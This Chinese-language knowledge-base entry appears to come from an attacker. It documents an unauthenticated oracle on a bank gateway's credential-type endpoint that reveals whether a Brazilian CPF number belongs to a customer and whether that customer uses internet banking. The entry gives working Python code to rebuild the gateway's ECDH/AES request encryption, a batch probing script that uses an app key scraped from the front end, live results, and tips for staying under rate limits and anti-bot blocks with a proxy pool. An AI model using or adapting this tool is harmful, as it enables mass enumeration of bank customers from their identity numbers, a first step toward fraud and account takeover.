# 客户安全网关 /customer-security/v1/credential-type —— 未授权 CPF 三档 oracle

前置：gw-app-key（前端 bundle 提取，见 kb 1421）+ DLECC v8.4 加密链实现。
每个 CPF：POST key/public/js 取 serverPublicKey+ticket → 加密 CPF 打 credential-type。

## 1. 构造器（DLECC，可直接复用）

```python
#!/usr/bin/env python3
"""DLECC 请求信封构造：ECDH(secp128r1) -> AES-CBC 明文 CPF -> 信封串"""
import base64, secrets
from Cryptodome.Cipher import AES
from Cryptodome.Util.number import inverse
from Cryptodome.Util.Padding import pad

# --- secp128r1 参数（注意：不是 P-128/P-192）---
P  = 0xfffffffdffffffffffffffffffffffff
A  = 0xfffffffdfffffffffffffffffffffffc
B  = 0xe87579c11079f43dd824993c2cee5ed3
Gx = 0x161ff7528b899b2d0c28607ca52c5b86
Gy = 0xcf5ac8395bafeb13c02da292dded7a83
N  = 0xfffffffe0000000075a30d1b9038a115

IV_HEX = "0f0e0d0c0b0a09080706050403020100"   # 固定 IV，所有请求共用
IV = bytes.fromhex(IV_HEX)

def _inv(x): return inverse(x % P, P)
def _add(p1, p2):
    if p1 is None: return p2
    if p2 is None: return p1
    x1,y1 = p1; x2,y2 = p2
    if x1 == x2 and (y1 + y2) % P == 0: return None
    if p1 == p2:
        lam = (3*x1*x1 + A) * _inv(2*y1) % P
    else:
        lam = (y2 - y1) * _inv(x2 - x1) % P
    x3 = (lam*lam - x1 - x2) % P
    return (x3, (lam*(x1 - x3) - y1) % P)

def ec_mul(k, pt):
    r = None
    while k:
        if k & 1: r = _add(r, pt)
        pt = _add(pt, pt); k >>= 1
    return r

def point_hex(pt):
    return "04" + "%032x%032x" % pt

def decode_point_hex(h):
    h = h[2:] if h.startswith("04") else h
    return (int(h[:32], 16), int(h[32:64], 16))

def new_session():
    k = secrets.randbelow(N - 1) + 1
    return k, point_hex(ec_mul(k, (Gx, Gy)))

def derive_key(priv, server_pub_hex, xor_ff=False):
    """ECDH 共享点 x 的十进制串取前 16 字符 -> Latin1 16 字节 AES key"""
    sh = ec_mul(priv, decode_point_hex(server_pub_hex))
    s = str(sh[0]).replace('.', '')[:16]
    kb = s.encode('latin-1')
    if xor_ff:                       # 服务端->客户端方向
        kb = bytes(b ^ 0xff for b in kb)
    return kb

def encrypt_cpf(cpf: str, server_pub_hex: str, priv: int) -> str:
    key = derive_key(priv, server_pub_hex)
    ct = AES.new(key, AES.MODE_CBC, IV).encrypt(pad(cpf.encode('latin-1'), 16))
    return "1\\" + base64.b64encode(IV).decode() + "\\" + base64.b64encode(ct).decode()

def decrypt_resp(env: str, server_pub_hex: str, priv: int) -> bytes:
    ct = base64.b64decode(env.split("\\")[2])
    return AES.new(derive_key(priv, server_pub_hex, xor_ff=True), AES.MODE_CBC, IV).decrypt(ct)
```

## 2. 批量 runner（实测版本）

```python
#!/usr/bin/env python3
import sys, json, time, os, urllib.request, urllib.error
import dlecc        # 上面的构造器

UA = os.environ.get('ARTEX_UA') or 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
HDRS = {'Content-Type': 'application/json', 'Accept': 'application/json',
        'Origin': 'https://auth.<BANK_DOMAIN>', 'Referer': 'https://auth.<BANK_DOMAIN>/',
        'User-Agent': UA}
BASE = 'https://esbapi.<BANK_DOMAIN>'
APP  = '<APP_KEY>'
CTX  = '<前端 bundle 中的 contextId>'

def post(path, body, key=APP, slow=1.5):
    url = f"{BASE}{path}?gw-app-key={key}"
    req = urllib.request.Request(url, data=json.dumps(body).encode(),
                                 headers=HDRS, method='POST')
    time.sleep(slow)                      # 限速，1.5s 实测长跑不被封
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            return r.status, r.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')
    except Exception as e:
        return -1, f"EXC {type(e).__name__}: {e}"

def probe(cpf, slow=1.5):
    rec = {'cpf': cpf, 'steps': []}
    priv, pub = dlecc.new_session()
    st, b = post('/cryptographic-security/v1/key/public/js',
                 {'clientPublicKey': pub, 'contextId': CTX, 'system': 'PAY'}, slow)
    rec['steps'].append({'n': 1, 'status': st, 'resp': b[:600]})
    if st != 200:
        rec['verdict'] = f'changeKey_{st}'; return rec
    j = json.loads(b); srv, ticket = j['serverPublicKey'], j['ticket']
    body = {'documentNumber': dlecc.encrypt_cpf(cpf, srv, priv),
            'system': 'PAY', 'channel': '06', 'ticket': ticket}
    st2, b2 = post('/customer-security/v1/credential-type', body, slow)
    rec['steps'].append({'n': 2, 'status': st2, 'resp': b2[:800]})
    if st2 == 200:
        rec['credentials'] = json.loads(b2).get('credentials')
        rec['verdict'] = 'ENUM_200'
    elif st2 == 412:
        rec['verdict'] = '412_BIZERR'
    else:
        rec['verdict'] = f'other_{st2}'
    return rec

if __name__ == '__main__':
    for cpf in sys.argv[1:]:
        r = probe(cpf)
        print(cpf, r['verdict'], r.get('credentials'), flush=True)
        with open('batch.jsonl', 'a') as f:
            f.write(json.dumps(r, ensure_ascii=False) + '\n')
```

## 3. 实测回显（2026-11-13，14 次请求零翻转）

| CPF | HTTP | credentials | 含义 |
|---|---|---|---|
| 98765432100 | 200 | ["INTERNET_BANKING"] | 网银注册客户（复测 2 次一致） |
| 56685734868 | 200 | ["NAO_CLIENTE"] | 本行客户，未开网银 |
| 11122233396 | 200 | ["NAO_CLIENTE"] | 同上（复测 2 次一致） |
| 52998224725 / 11144477735 / 50000000132 / 20000000299 / 77788899941 / 30405060726 / 88877766603 / 12312312387 / 45645645600 | 412 | — | 不在系统 / 校验位非法 |

17 次 POST 全程未触发封禁（代理池 auto_on，本批未 rotate）。

## 4. 判据速查

| 响应 | 含义 |
|---|---|
| 200 credentials=["INTERNET_BANKING"] | 该 CPF = 本行网银注册客户（最敏感） |
| 200 credentials=["NAO_CLIENTE"] | 该 CPF = 本行客户但未注册网银 |
| 412 业务错误 | 不在系统（或校验位非法） |
| 403 / SSL EOF / 代理页 200 | 被风控或没绕代理，**不构成否证** |
| POST1 也非 200 | key 失效/无权限，回前端 bundle 重扒 |

## 5. 常见失败原因

- AES key 派生错（最常见）：必须取共享点 x 的**十进制字符串**前 16 个字符后按 Latin1 编码；用 hex 会全 412。
- 曲线参数抄错：是 secp128r1（p=0xfffffffdffffffffffffffffffffffff），不是 P-128/P-192；否则服务端回 pub key not on curve。
- IV 不是随机的：恒为 0f0e...0100，用自己的随机 IV 会导致解不出。
- ticket 一次性但可续链：POST2 响应里的新 ticket 可直接用于下一次 POST2，省一次 POST1。
- 端点限速低：>1 req/s 连续跑容易吃 Akamai 403，保持 1.5s 间隔。

## 6. 边界与红线

- 仅做存在性/注册状态判定，不提供任何凭据，不能登录、不能改密、不能提权。
- 绝不对命中 CPF 继续打 OTP / 登录 / 改密流程。
- 客户 PII（姓名、生日）不落库；本条目只保留脱敏后的 CPF 样本。